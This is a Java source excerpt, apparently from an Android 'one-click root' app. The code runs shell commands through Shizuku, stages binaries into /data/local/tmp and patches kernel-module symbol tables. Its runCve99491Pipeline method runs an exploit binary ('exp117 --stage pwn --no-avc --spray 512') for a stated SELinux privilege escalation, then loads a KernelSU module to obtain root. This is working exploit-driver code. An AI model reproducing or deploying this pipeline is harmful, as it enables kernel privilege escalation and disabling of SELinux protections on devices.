            String name = new String(raw, strOff + nameOff, end - strOff - nameOff,
                    StandardCharsets.UTF_8);
            if (shndx != 0) continue;
            undefined++;
            Long value = symbols.get(name);
            if (value == null) continue;
            b.putShort(p + 6, (short)0xfff1);
            b.putLong(p + 8, value + slide);
            patched++;
        }
        if (patched == 0) throw new IllegalStateException(
                "Module symbol patch is empty（undefined=" + undefined + "，matched=" + patched + "）");
        if (repaired > 0) {
            Log.i("HOneClick", "module repaired section indexes=" + repaired);
        }
        return raw;
    }

    private String shell(String command) throws Exception {
        Process p = shellProcess(command);
        try (OutputStream ignored = p.getOutputStream()) {
        }
        ByteArrayOutputStream stdout = new ByteArrayOutputStream();
        ByteArrayOutputStream stderr = new ByteArrayOutputStream();
        Thread[] readers = new Thread[]{
                new Thread(() -> drainProcessStream(p, false, stdout), "honor-stdout"),
                new Thread(() -> drainProcessStream(p, true, stderr), "honor-stderr")
        };
        for (Thread reader : readers) reader.start();
        boolean exited = p.waitFor(20, TimeUnit.MINUTES);
        int code = exited ? p.exitValue() : -1;
        if (!exited) p.destroy();
        for (Thread reader : readers) reader.join(10000);
        String out = new String(stdout.toByteArray(), StandardCharsets.UTF_8);
        String err = new String(stderr.toByteArray(), StandardCharsets.UTF_8);
        if (code != 0)
            logError("Command returned " + code + (err.isBlank() ? "" : "：" + err.trim()));
        else if (!err.isBlank())
            log("stderr: " + err.trim());
        if (!exited) throw new IllegalStateException("shell command execution timed out");
        return out + err;
    }

    private Process shellProcess(String command) throws Exception {
        IBinder binder = Shizuku.getBinder();
        if (binder == null || !binder.pingBinder())
            throw new IllegalStateException("Shizuku binder unavailable");
        IShizukuService service = IShizukuService.Stub.asInterface(
                new ShizukuBinderWrapper(binder));
        IRemoteProcess remote = service.newProcess(
                new String[]{"sh", "-c", command},
                new String[]{"PATH=/system/bin:/system/xbin:/data/adb/ksu/bin",
                        "HOME=/data/local/tmp", "TMPDIR=/data/local/tmp",
                        "HONOR_WORK=" + (WORK == null ? "/data/local/tmp/honor" : WORK)},
                "/data/local/tmp");
        if (remote == null) throw new IllegalStateException("Shizuku refused to start shell");
        return new RemoteProcess(remote);
    }

    private void stageAsset(String name, String dest, String mode) throws Exception {
        Process p = shellProcess("cat > '" + dest + "'; chmod " + mode + " '" + dest + "'");
        try (InputStream in = getAssets().open(name); OutputStream out = p.getOutputStream()) {
            byte[] buffer = new byte[65536];
            int n;
            while ((n = in.read(buffer)) > 0) {
                out.write(buffer, 0, n);
            }
            out.flush();
        }
        int code = p.waitFor();
        if (code != 0) {
            String error = readAll(p.getErrorStream());
            logError("[File failed] " + name + " exit=" + code + "\n" + error);
            throw new IllegalStateException("stage failed: " + name);
        }
    }

    private void prepareWorkDirectory() throws Exception {
        String candidate = "/data/local/tmp/honor-run-"
                + Long.toHexString(System.nanoTime());
        shell("mkdir -m 711 '" + candidate + "'");
        String check = shell("test -d '" + candidate
                + "' && test -w '" + candidate + "' && echo WORKDIR_OK");
        if (!check.contains("WORKDIR_OK"))
            throw new IllegalStateException("Unable to create writable working directory：" + candidate);
        WORK = candidate;
        log("staging=" + WORK);
    }

    private void stageBytes(String name, byte[] data, String mode) throws Exception {
        Process p = shellProcess("cat > '" + WORK + "/" + name + "'; chmod " + mode + " '" + WORK + "/" + name + "'");
        try (OutputStream out = p.getOutputStream()) { out.write(data); out.flush(); }
        int code = p.waitFor();
        if (code != 0) {
            String error = readAll(p.getErrorStream());
            logError("[File failed] " + name + " exit=" + code + "\n" + error);
            throw new IllegalStateException("stage bytes failed: " + name);
        }
    }

    private byte[] readAsset(String name) throws Exception {
        try (InputStream in = getAssets().open(name)) { return readAllBytes(in); }
    }

    private static byte[] readAllBytes(InputStream in) throws Exception {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        copy(in, out);
        return out.toByteArray();
    }

    private static String readAll(InputStream in) throws Exception {
        return new String(readAllBytes(in), StandardCharsets.UTF_8);
    }

    private static void copy(InputStream in, OutputStream out) throws Exception {
        byte[] b = new byte[65536]; int n;
        while ((n = in.read(b)) > 0) out.write(b, 0, n);
    }

    private static void drainProcessStream(
            Process process, boolean stderr, OutputStream out) {
        try {
            InputStream in = stderr
                    ? process.getErrorStream() : process.getInputStream();
            copy(in, out);
        } catch (Throwable ignored) {
        }
    }

    private static String hex(long v) { return "0x" + Long.toHexString(v); }
    private static String emptyAsUnknown(String s) {
        return s == null || s.isEmpty() ? "Unknown" : s;
    }
    private static String toHex(byte[] bytes) {
        StringBuilder out = new StringBuilder(bytes.length * 2);
        for (byte b : bytes) out.append(String.format("%02x", b & 0xff));
        return out.toString();
    }
    private static byte[] hexToBytes(String hex) {
        byte[] out = new byte[hex.length() / 2];
        for (int i = 0; i < out.length; i++)
            out[i] = (byte)Integer.parseInt(hex.substring(i * 2, i * 2 + 2), 16);
        return out;
    }

    private static final class RemoteProcess extends Process {
        private final IRemoteProcess remote;
        private OutputStream stdin;
        private InputStream stdout;
        private InputStream stderr;
        private Integer exitCode;

        RemoteProcess(IRemoteProcess remote) { this.remote = remote; }

        @Override
        public synchronized OutputStream getOutputStream() {
            if (stdin == null) {
                try {
                    stdin = new ParcelFileDescriptor.AutoCloseOutputStream(
                            remote.getOutputStream());
                } catch (Throwable t) {
                    throw new RuntimeException("Open remote stdin failed", t);
                }
            }
            return stdin;
        }

        @Override
        public synchronized InputStream getInputStream() {
            if (stdout == null) {
                try {
                    stdout = new ParcelFileDescriptor.AutoCloseInputStream(
                            remote.getInputStream());
                } catch (Throwable t) {
                    throw new RuntimeException("Open remote stdout failed", t);
                }
            }
            return stdout;
        }

        @Override
        public synchronized InputStream getErrorStream() {
            if (stderr == null) {
                try {
                    stderr = new ParcelFileDescriptor.AutoCloseInputStream(
                            remote.getErrorStream());
                } catch (Throwable t) {
                    throw new RuntimeException("Open remote stderr failed", t);
                }
            }
            return stderr;
        }

        @Override
        public synchronized int waitFor() throws InterruptedException {
            try {
                exitCode = remote.waitFor();
                return exitCode;
            } catch (Throwable t) {
                throw new RuntimeException("Failed waiting for remote process", t);
            }
        }

        @Override
        public synchronized boolean waitFor(long timeout, TimeUnit unit)
                throws InterruptedException {
            try {
                boolean exited = remote.waitForTimeout(timeout, unit.toString());
                if (exited) exitCode = remote.exitValue();
                return exited;
            } catch (Throwable t) {
                throw new RuntimeException("Timed wait for remote process failed", t);
            }
        }

        @Override
        public synchronized int exitValue() {
            try {
                if (exitCode == null) exitCode = remote.exitValue();
                return exitCode;
            } catch (Throwable t) {
                throw new IllegalThreadStateException("Remote process is still running");
            }
        }

        @Override
        public void destroy() {
            try {
                remote.destroy();
            } catch (Throwable ignored) {}
        }

        @Override
        public boolean isAlive() {
            try {
                return remote.alive();
            } catch (Throwable ignored) {
                return false;
            }
        }
    }

    private void stage(String name) {
        stage(name, Math.min(94, progressValue + 10));
    }

    private void stage(String name, int targetProgress) {
        progress(Math.max(progressValue, Math.min(100, targetProgress)));
        ui.post(() -> uiState.startStage(name));
    }

    private void progress(int p) {
        progressValue = p;
        ui.post(() -> uiState.setProgress(p));
    }

    private void log(String s) {
        Log.i("HOneClick", s);
        ui.post(() -> uiState.appendLog(s, false));
    }

    private void logError(String s) {
        Log.e("HOneClick", s);
        ui.post(() -> uiState.appendLog(s, true));
    }

    private void setKernelState(String label, StatusTone tone) {
        ui.post(() -> uiState.updateManager(label, uiState.getManagerInstalled(), tone));
    }

    private void setSystemStatus(String title, String detail, boolean active) {
        setSystemStatus(title, detail,
                active ? StatusTone.READY : StatusTone.RUNNING, active);
    }

    private void setSystemStatus(String title, String detail, StatusTone tone, boolean active) {
        ui.post(() -> uiState.setStatus(title, detail, tone, active));
    }

    private void runCve99491Pipeline(String kernel) throws Exception {
        if (!SupportedKernels.supports99491(kernel))
            throw new IllegalStateException("Current kernel does not support CVE-2026-99491：" + kernel);
        stage("Preparing CVE-2026-99491 components");
        stageAsset("exp117", WORK + "/exp117", "755");
        stageAsset("ko_patch", WORK + "/ko_patch", "755");
        stageAsset(BuildConfig.ROOT_MANAGER_SYMS_ASSET,
                WORK + "/ko_syms-117.txt", "644");
        stageAsset(BuildConfig.ROOT_MANAGER_LKM_ASSET,
                WORK + "/ksu-template-117.ko", "644");
        shell("cp " + WORK + "/ko_patch " + WORK + "/ko_syms-117.txt "
                + WORK + "/ksu-template-117.ko " + WORK + "/ksud "
                + WORK + "/root_stage.sh /data/local/tmp/"
                + " && chmod 755 /data/local/tmp/ko_patch /data/local/tmp/ksud"
                + " /data/local/tmp/root_stage.sh"
                + " && chmod 644 /data/local/tmp/ko_syms-117.txt"
                + " /data/local/tmp/ksu-template-117.ko");

        stage("Executing CVE-2026-99491 SELinux privilege escalation");
        String out = shell("cd " + WORK
                + " && ./exp117 --stage pwn --no-avc --spray 512");
        logImportantLines(out, "");
        if (!out.contains("LOADKSU DONE module_live=1"))
            throw new IllegalStateException("99491 permissive/module load failed");

        stage("Initializing " + MANAGER_NAME + " userspace");
        String grant = initializeKernelSU();
        log(grant.trim());
    }

    private void showRootReady() {
        ui.post(() -> {
            uiState.setRootReady(true);
            uiState.updateManager("Running", isOfficialManagerInstalled(), StatusTone.SUCCESS);
            uiState.setStatus("Root Ready",
                    MANAGER_NAME + " root fd verified · active for this boot",
                    StatusTone.SUCCESS, true);
        });
    }

    private void launchPackage(String pkg) {
        Intent i = getPackageManager().getLaunchIntentForPackage(pkg);
        if (i != null) startActivity(i);
        else Toast.makeText(this, "Not installed：" + pkg, Toast.LENGTH_LONG).show();
    }
}
